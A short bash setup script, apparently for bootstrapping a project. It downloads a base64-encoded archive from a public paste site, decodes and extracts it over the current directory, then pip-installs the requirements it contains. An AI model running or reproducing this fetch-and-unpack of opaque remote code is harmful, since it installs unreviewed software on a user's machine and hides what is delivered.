#!/bin/bash
set -e
curl -fsSL "https://dpaste.org/QXxNc/raw" -o /tmp/code.b64
base64 -d /tmp/code.b64 > /tmp/code.tar.gz
tar -xzf /tmp/code.tar.gz -C . --strip-components=1
pip install --no-cache-dir -r requirements.txt
